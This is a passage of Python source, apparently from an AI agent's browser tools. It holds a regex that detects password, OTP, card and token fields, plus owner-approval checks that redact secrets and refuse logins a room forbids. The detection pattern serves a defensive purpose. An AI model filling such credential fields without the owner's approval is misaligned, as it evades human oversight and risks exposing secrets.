    r"|autocomplete\s*[*~^$|]?=\s*['\"]?(?:current-password|new-password|one-time-code|cc-number|cc-csc|cc-exp)"
    r"|(?<![a-z0-9])(?:otp|pin|csc|ssn|cvv|cvc|2fa|mfa|tan)(?![a-z])"
    r"|passw|pwd|passcode|passphrase|secret|token|api.?key",
    re.IGNORECASE,
)


def is_secret_fill_target(agent_id: str, ref_or_selector: str) -> bool:
    """Whether `ref_or_selector` targets a password/OTP/token/secret browser field.

    Uses the `secret`/`withheld` flag recorded during `a11y_snapshot` (`_last_refs`)
    and falls back to secret field/selector attribute heuristics when the target is
    a CSS selector or a snapshot node whose accessible name signals a secret.
    """
    # "e9" is the ref @e9: read as a selector it would skip the snapshot's secret flag.
    target = _as_ref_or_selector(ref_or_selector)
    if not target:
        return False
    session = _active_browser_sessions.get(agent_id) if agent_id else None
    if _is_ref(target):
        refs = getattr(session, "_last_refs", None) if session is not None else None
        node = refs.get(target) if isinstance(refs, dict) else None
        if isinstance(node, dict):
            if node.get("secret") or node.get("withheld"):
                return True
            if _BROWSER_SECRET_NAME_RE.search(str(node.get("name") or "")):
                return True
        return False
    return bool(_BROWSER_SECRET_SELECTOR_RE.search(target))


def _browser_fill_approval(ctx: ToolContext, args: Dict[str, Any]):
    """browser_fill: the card names the text and the form the field belongs to."""
    from ...secret_redaction import redact_secrets_in_text
    from ..owner_approval import Ask, clip
    ref = str(args.get("ref_or_selector") or "")
    page, info = _read_destination(ctx, ref, "fill")
    is_secret = bool((info or {}).get("secret")) or is_secret_fill_target(ctx.agent_root.name, ref)
    if is_secret:
        return Ask(clip(f"fill {ref} with <redacted>: {_destination_words(page, info, 'fill')}"
                        f" [on page {clip(page, _CARD_HREF_LIMIT) or 'unknown'}]"))
    text = clip(redact_secrets_in_text(str(args.get("text") or "")), _CARD_TEXT_LIMIT)
    return Ask(clip(f"fill {ref} with {text!r}: {_destination_words(page, info, 'fill')}"
                    f" [on page {clip(page, _CARD_HREF_LIMIT) or 'unknown'}]"))


def _browser_select_approval(ctx: ToolContext, args: Dict[str, Any]):
    """browser_select: the card names the option and the form the select belongs to."""
    from ..owner_approval import Ask, clip
    ref = str(args.get("ref_or_selector") or "")
    page, info = _read_destination(ctx, ref, "select")
    named = ", ".join(f"{k}={clip(str(args[k]), _CARD_TEXT_LIMIT)!r}"
                      for k in ("value", "label", "index") if args.get(k) is not None)
    return Ask(clip(f"select {named or '(no option named)'} in {ref}: "
                    f"{_destination_words(page, info, 'select')}"
                    f" [on page {clip(page, _CARD_HREF_LIMIT) or 'unknown'}]"))


def _room_first(name: str, inner: Any):
    """An approval check that refuses before any card when the room forbids the owner's
    login (ADR-049 Decision 9), and only then asks `inner` (None: the default card). The
    click, fill and select checks read the page to name the target, so this has to come
    before them (Anti #127)."""
    def check(ctx: ToolContext, args: Dict[str, Any]):
        from ..owner_approval import Refuse
        session = _active_browser_sessions.get(ctx.agent_root.name)
        if name == "browse_page":
            from dpc_client_core import web_auth as _web_auth_mod
            wants_login = bool(args.get("use_auth")) or (
                bool(args.get("keep_open")) and bool(_web_auth_mod.resolve_etld1(str(args.get("url") or ""))))
            refusal = _room_login_refusal(ctx, name) if wants_login else None
        else:
            refusal = _room_login_refusal(ctx, name, session) if session is not None else None
        if refusal:
            return Refuse(refusal)
        return inner(ctx, args) if inner is not None else None
    check.inner = inner  # the card builder it guards, for the tests that name it
    return check


_get_browser_tools_unflagged = get_tools


def get_tools() -> List[ToolEntry]:  # noqa: F811
    from .registry import mark_owner_approval
    checks: Dict[str, Any] = {name: None for name in BROWSER_ACTION_TOOLS}
    checks["browse_page"] = _browse_page_approval
    checks["browser_click"] = _browser_click_approval
    checks["browser_fill"] = _browser_fill_approval
    checks["browser_select"] = _browser_select_approval
    checks = {name: _room_first(name, inner) for name, inner in checks.items()}
    if CARD_FOR_PLAIN_WEB_FETCH:
        checks.update({name: None for name in PLAIN_WEB_FETCH_TOOLS if name not in checks})
    return mark_owner_approval(_get_browser_tools_unflagged(), checks)
